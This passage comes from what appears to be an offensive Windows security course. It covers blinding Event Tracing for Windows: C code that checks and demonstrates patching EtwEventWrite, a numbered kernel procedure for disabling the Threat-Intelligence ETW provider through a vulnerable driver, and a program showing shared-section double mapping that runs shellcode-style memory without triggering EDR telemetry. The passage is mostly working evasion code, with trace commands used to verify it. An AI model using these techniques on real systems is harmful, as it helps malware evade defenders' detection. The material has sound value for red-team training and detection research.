# offensive-windows-boundaries (continued - part 27)

    const char* functions[] = {
        "EtwEventWrite",
        "EtwEventWriteEx",
        "EtwEventWriteFull"
    };

    BYTE patchSig[] = { 0x48, 0x33, 0xC0, 0xC3 };  // xor rax,rax; ret

    for (int i = 0; i < 3; i++) {
        FARPROC pFunc = GetProcAddress(hNtdll, functions[i]);
        if (!pFunc) continue;

        BYTE bytes[4];
        memcpy(bytes, pFunc, 4);

        BOOL isPatched = (memcmp(bytes, patchSig, 4) == 0);

        printf("  %-20s @ 0x%p - %s\n",
               functions[i],
               pFunc,
               isPatched ? "[PATCHED]" : "[INTACT]");

        if (!isPatched) {
            printf("    First 4 bytes: %02X %02X %02X %02X\n",
                   bytes[0], bytes[1], bytes[2], bytes[3]);
        }
    }

    return TRUE;
}

int main(int argc, char* argv[]) {
    printf("========================================\n");
    printf("ETW Provider Patching - Telemetry Blind\n");
    printf("========================================\n");

    printf("\nPRIVILEGE INFO:\n");
    printf("  - Patching ETW: NO admin required (own process memory)\n");
    printf("  - Trace verification: Admin helpful but not required\n\n");

    // Show current status
    VerifyPatchStatus();

    // Test ETW suppression
    TestEtwSuppression();

    // Check for .NET
    FindAndPatchDotNetETW();

    printf("\n========================================\n");
    printf("SUMMARY:\n");
    printf("  ETW patching demonstrated successfully!\n");
    printf("  Check test.etl to verify 5 events before patch, 0 after.\n");
    printf("\n");
    printf("LIMITATIONS:\n");
    printf("  - Only affects usermode ETW in this process\n");
    printf("  - Kernel ETW providers still report activity\n");
    printf("  - Modern EDRs use kernel providers (harder to blind)\n");
    printf("  - Process creation still visible via Kernel-Process provider\n");
    printf("========================================\n");

    return 0;
}
```

```bash
cl src\etw_patch.c /Fe:bin\etw_patch.exe advapi32.lib
# run as admin
.\bin\etw_patch.exe
tracerpt test.etl -summary summary.txt
type summary.txt
tracerpt test.etl -o test.xml -of XML
notepad .\test.xml
```

#### Technique 2: Threat Intelligence ETW Provider

```text
┌─────────────────────────────────────────────────────────────────┐
│     Microsoft-Windows-Threat-Intelligence ETW Provider          │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  THE MOST SECURITY-CRITICAL ETW PROVIDER                        │
│                                                                 │
│  GUID: {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}                   │
│                                                                 │
│  What it monitors:                                              │
│  ├── NtAllocateVirtualMemory (RWX allocations)                  │
│  ├── NtProtectVirtualMemory  (RW->RX transitions)               │
│  ├── NtMapViewOfSection      (section mapping)                  │
│  ├── NtWriteVirtualMemory    (remote writes)                    │
│  ├── NtQueueApcThread        (APC injection)                    │
│  └── Process/thread creation from kernel                        │
│                                                                 │
│  WHY IT MATTERS:                                                │
│  ├── Fires from KERNEL MODE (can't patch from usermode!)        │
│  ├── Only PPL-protected processes can consume it                │
│  ├── Defender ATP relies on this for memory detection           │
│  ├── CrowdStrike/SentinelOne kernel drivers consume it          │
│  └── Detects shellcode injection, reflective loading, etc       │
│                                                                 │
│  ATTACK DIFFICULTY:                                             │
│  ├── Usermode patch: IMPOSSIBLE (kernel provider)               │
│  ├── Kernel patch:   Requires driver load (BYOVD? PPL bypass?)  │
│  ├── Disable session: Requires SYSTEM + knowledge of session    │
│  └── Avoid triggers:  Use syscalls that don't fire TI events    │
│                                                                 │
│  UPDATE:                                                        │
│  ├── Post-CrowdStrike incident, Microsoft moving EDRs to        │
│  │   usermode with ENHANCED kernel ETW reliance                 │
│  ├── TI ETW provider MORE critical than ever for detection      │
│  ├── Hardware breakpoint abuse now triggers TI events           │
│  └── Kernel access harder (VBS, HVCI more common)               │
│                                                                 │
│  WEEK 7 CONNECTION:                                             │
│  Day 3 (PPL) -> needed to protect TI consumers                  │
│  Day 6 (ETW) -> attacking what those consumers receive          │
│  If you bypassed PPL, you can disable the TI consumer           │
│  If you can't, you must blind the TI provider at kernel level   │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

```c
// ti_etw_analysis.c - Analyze and demonstrate TI ETW evasion
// Compile: cl src\ti_etw_analysis.c /Fe:bin\ti_etw_analysis.exe advapi32.lib ntdll.lib

#include <windows.h>
#include <evntrace.h>
#include <evntcons.h>
#include <stdio.h>
#include <winternl.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

/*
THREAT INTELLIGENCE ETW - KERNEL SIDE
══════════════════════════════════════

The TI ETW provider is registered by the kernel itself:
  - nt!EtwThreatIntProvRegHandle stores the registration
  - Events fired inline in kernel memory management functions
  - Example: MiAllocateVirtualMemory -> EtwTiLogAllocExecVm

KERNEL STRUCTURES (via WinDbg):
  dt nt!_ETW_GUID_ENTRY
  dt nt!_ETW_REG_ENTRY
  dt nt!_TRACE_ENABLE_INFO

  The _TRACE_ENABLE_INFO.IsEnabled field controls event delivery.
  If set to 0, the kernel skips the ETW event write.

KERNEL ATTACK:
  1. Find nt!EtwThreatIntProvRegHandle
  2. Walk to _ETW_REG_ENTRY -> _ETW_GUID_ENTRY
  3. Walk _ETW_GUID_ENTRY.EnableInfo[]
  4. Set EnableInfo[x].IsEnabled = 0
  5. TI events stop firing

  This requires a kernel read/write primitive:
  ├── BYOVD driver (Day 4 connection - WDAC may block!)
  ├── PPL bypass + Defender process manipulation
  └── Kernel exploit from Week 11

NOTE: Kernel access is harder than ever:
  - VBS (Virtualization-Based Security) more common
  - HVCI (Hypervisor-Protected Code Integrity) blocks unsigned drivers
  - Microsoft moving EDRs to usermode, but TI ETW stays in kernel
  - Post-CrowdStrike, kernel driver signing more scrutinized
*/

// TI Provider GUID: {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}
static const GUID ThreatIntelGuid =
    { 0xF4E1897C, 0xBB5D, 0x5668, { 0xF1, 0xD8, 0x04, 0x0F, 0x4D, 0x8D, 0xD3, 0x44 } };

// Ntdll function typedefs
typedef NTSTATUS (NTAPI *pNtCreateSection)(
    PHANDLE SectionHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PLARGE_INTEGER MaximumSize,
    ULONG SectionPageProtection,
    ULONG AllocationAttributes,
    HANDLE FileHandle
);

typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
    HANDLE SectionHandle,
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    SIZE_T CommitSize,
    PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize,
    DWORD InheritDisposition,
    ULONG AllocationType,
    ULONG Win32Protect
);

typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(
    HANDLE ProcessHandle,
    PVOID BaseAddress
);

// Query TI provider registration status
BOOL QueryTIProvider() {
    printf("\n=== Querying Threat Intelligence ETW Provider ===\n\n");

    // Use logman to query the provider
    printf("[*] Checking TI provider registration...\n");
    int result = system("logman query providers \"{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}\" 2>nul");

    if (result == 0) {
        printf("[+] TI provider is registered\n");
    } else {
        printf("[!] Could not query TI provider (may require admin)\n");
    }

    return TRUE;
}

// Enumerate active ETW sessions consuming TI events
BOOL EnumerateTISessions() {
    printf("\n=== Enumerating Sessions Consuming TI Events ===\n\n");

    // Query all active trace sessions
    ULONG bufferSize = 1024 * 1024; // 1MB buffer
    PEVENT_TRACE_PROPERTIES* pSessions = (PEVENT_TRACE_PROPERTIES*)malloc(bufferSize);
    if (!pSessions) {
        printf("[-] Memory allocation failed\n");
        return FALSE;
    }

    ULONG sessionCount = 64; // Max sessions to query
    ULONG status = QueryAllTracesA((PEVENT_TRACE_PROPERTIES*)pSessions, sessionCount, &sessionCount);

    if (status != ERROR_SUCCESS && status != ERROR_MORE_DATA) {
        printf("[-] QueryAllTraces failed: %lu\n", status);
        printf("    (Requires admin privileges)\n");
        free(pSessions);
        return FALSE;
    }

    printf("[+] Found %lu active ETW sessions\n\n", sessionCount);

    // Look for sessions that might consume TI events
    printf("[*] Sessions likely consuming TI events:\n");
    BOOL foundTI = FALSE;

    for (ULONG i = 0; i < sessionCount; i++) {
        PEVENT_TRACE_PROPERTIES pSession = (PEVENT_TRACE_PROPERTIES)((BYTE*)pSessions + (i * sizeof(EVENT_TRACE_PROPERTIES)));

        // Session names are typically at offset after the structure
        char* sessionName = (char*)((BYTE*)pSession + sizeof(EVENT_TRACE_PROPERTIES));

        // Check for Defender, Threat, Sentinel, etc.
        if (sessionName && (
            strstr(sessionName, "Defender") ||
            strstr(sessionName, "Threat") ||
            strstr(sessionName, "Sentinel") ||
            strstr(sessionName, "Security") ||
            strstr(sessionName, "WdFilter"))) {

            printf("    [!] %s\n", sessionName);
            foundTI = TRUE;
        }
    }

    if (!foundTI) {
        printf("    (No obvious TI consumers found - may be hidden/protected)\n");
    }

    free(pSessions);
    return TRUE;
}

void StartTITraceSession() {
    printf("\n[*] Starting TI ETW trace session...\n");
    printf("    (Requires admin)\n");

    // Stop any existing session first
    system("logman stop TITrace -ets >nul 2>&1");

    // Start trace with TI provider - capture ALLOCVM and PROTECTVM events
    int result = system("logman create trace TITrace -p {F4E1897C-BB5D-5668-F1D8-040F4D8DD344} 0xffffffffffffffff 0xff -o ti_trace.etl -ets >nul 2>&1");

    if (result == 0) {
        printf("[+] TI trace session started successfully\n");
        printf("    Events will be captured to ti_trace.etl\n");
        Sleep(500); // Give session time to initialize
    } else {
        printf("[!] Trace session creation failed (requires admin)\n");
        printf("    Test will continue but without trace verification\n");
    }
}

void StopTITraceSession() {
    printf("\n[*] Stopping TI trace session...\n");
    int result = system("logman stop TITrace -ets >nul 2>&1");
    if (result == 0) {
        printf("[+] Trace session stopped\n");

        // Check if ti_trace.etl exists
        FILE* f = fopen("ti_trace.etl", "rb");
        if (f) {
            fclose(f);
            printf("\n[+] ti_trace.etl file created successfully!\n");
            printf("    To view TI events:\n");
            printf("      tracerpt ti_trace.etl -o ti_trace.xml -of XML\n");
            printf("      notepad ti_trace.xml\n");
            printf("\n    Or generate summary:\n");
            printf("      tracerpt ti_trace.etl -summary ti_summary.txt\n");
            printf("      type ti_summary.txt\n");
        } else {
            printf("[!] ti_trace.etl not found\n");
        }
    }
}

// Demonstrate TI-triggering vs TI-evading memory allocation
BOOL DemonstrateEvasion() {
    printf("\n=== Demonstrating TI ETW Evasion ===\n\n");

    // Start TI trace session
    StartTITraceSession();

    // Get ntdll functions
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        printf("[-] Failed to get ntdll handle\n");
        return FALSE;
    }

    pNtCreateSection NtCreateSection = (pNtCreateSection)GetProcAddress(hNtdll, "NtCreateSection");
    pNtMapViewOfSection NtMapViewOfSection = (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    pNtUnmapViewOfSection NtUnmapViewOfSection = (pNtUnmapViewOfSection)GetProcAddress(hNtdll, "NtUnmapViewOfSection");

    if (!NtCreateSection || !NtMapViewOfSection || !NtUnmapViewOfSection) {
        printf("[-] Failed to resolve ntdll functions\n");
        return FALSE;
    }

    printf("\n[1] BAD: VirtualAlloc with RWX (triggers TI event)\n");
    printf("    This allocation will fire TI ETW event for RWX memory\n");

    LPVOID badAlloc = VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (badAlloc) {
        printf("    [+] Allocated RWX memory @ 0x%p\n", badAlloc);
        printf("    [!] SHOULD trigger TI event: KERNEL_THREATINT_TASK_ALLOCVM\n");
        Sleep(200); // Give ETW time to write event
        VirtualFree(badAlloc, 0, MEM_RELEASE);
    }

    printf("\n[2] BETTER: Two-step allocation (still triggers TI)\n");
    printf("    RW allocation -> write code -> change to RX\n");

    LPVOID betterAlloc = VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (betterAlloc) {
        printf("    [+] Allocated RW memory @ 0x%p\n", betterAlloc);
        printf("    [*] Writing shellcode...\n");
        memset(betterAlloc, 0xCC, 4096); // int3 instructions

        DWORD oldProtect;
        if (VirtualProtect(betterAlloc, 4096, PAGE_EXECUTE_READ, &oldProtect)) {
            printf("    [+] Changed to RX\n");
            printf("    [!] SHOULD trigger TI event: KERNEL_THREATINT_TASK_PROTECTVM\n");
            Sleep(200); // Give ETW time to write event
        }
        VirtualFree(betterAlloc, 0, MEM_RELEASE);
    }

    printf("\n[3] BEST: Shared section mapping (evades TI)\n");
    printf("    Create section -> map as RW -> map again as RX\n");
    printf("    No VirtualProtect call = no TI event!\n");

    HANDLE hSection = NULL;
    LARGE_INTEGER sectionSize;
    sectionSize.QuadPart = 4096;

    NTSTATUS status = NtCreateSection(
        &hSection,
        SECTION_ALL_ACCESS,
        NULL,
        &sectionSize,
        PAGE_EXECUTE_READWRITE,
        SEC_COMMIT,
        NULL
    );

    if (status == 0 && hSection) {
        printf("    [+] Created section handle: 0x%p\n", hSection);

        // Map as RW for writing
        PVOID rwView = NULL;
        SIZE_T viewSize = 0;
        status = NtMapViewOfSection(
            hSection,
            GetCurrentProcess(),
            &rwView,
            0, 0, NULL,
            &viewSize,
            1, // ViewShare
            0,
            PAGE_READWRITE
        );

        if (status == 0 && rwView) {
            printf("    [+] Mapped RW view @ 0x%p\n", rwView);
            printf("    [*] Writing shellcode to RW view...\n");
            memset(rwView, 0xCC, 4096);

            // Map again as RX for execution
            PVOID rxView = NULL;
            viewSize = 0;
            status = NtMapViewOfSection(
                hSection,
                GetCurrentProcess(),
                &rxView,
                0, 0, NULL,
                &viewSize,
                1, // ViewShare
                0,
                PAGE_EXECUTE_READ
            );

            if (status == 0 && rxView) {
                printf("    [+] Mapped RX view @ 0x%p\n", rxView);
                printf("    [+] SUCCESS: Code is executable without VirtualProtect!\n");
                printf("    [+] SHOULD NOT trigger TI event (no VirtualProtect/VirtualAlloc RWX)\n");
                Sleep(200); // Give ETW time (but no event should fire)

                printf("\n    EVASION PROOF:\n");
                printf("      - Section created with SEC_COMMIT (not suspicious)\n");
                printf("      - Mapped twice with different protections\n");
                printf("      - No VirtualProtect call = no EtwTiLogProtectExecVm\n");
                printf("      - Shellcode visible in RX view, writable in RW view\n");

                NtUnmapViewOfSection(GetCurrentProcess(), rxView);
            }

            NtUnmapViewOfSection(GetCurrentProcess(), rwView);
        }

        CloseHandle(hSection);
    } else {
        printf("    [-] NtCreateSection failed: 0x%08X\n", status);
    }
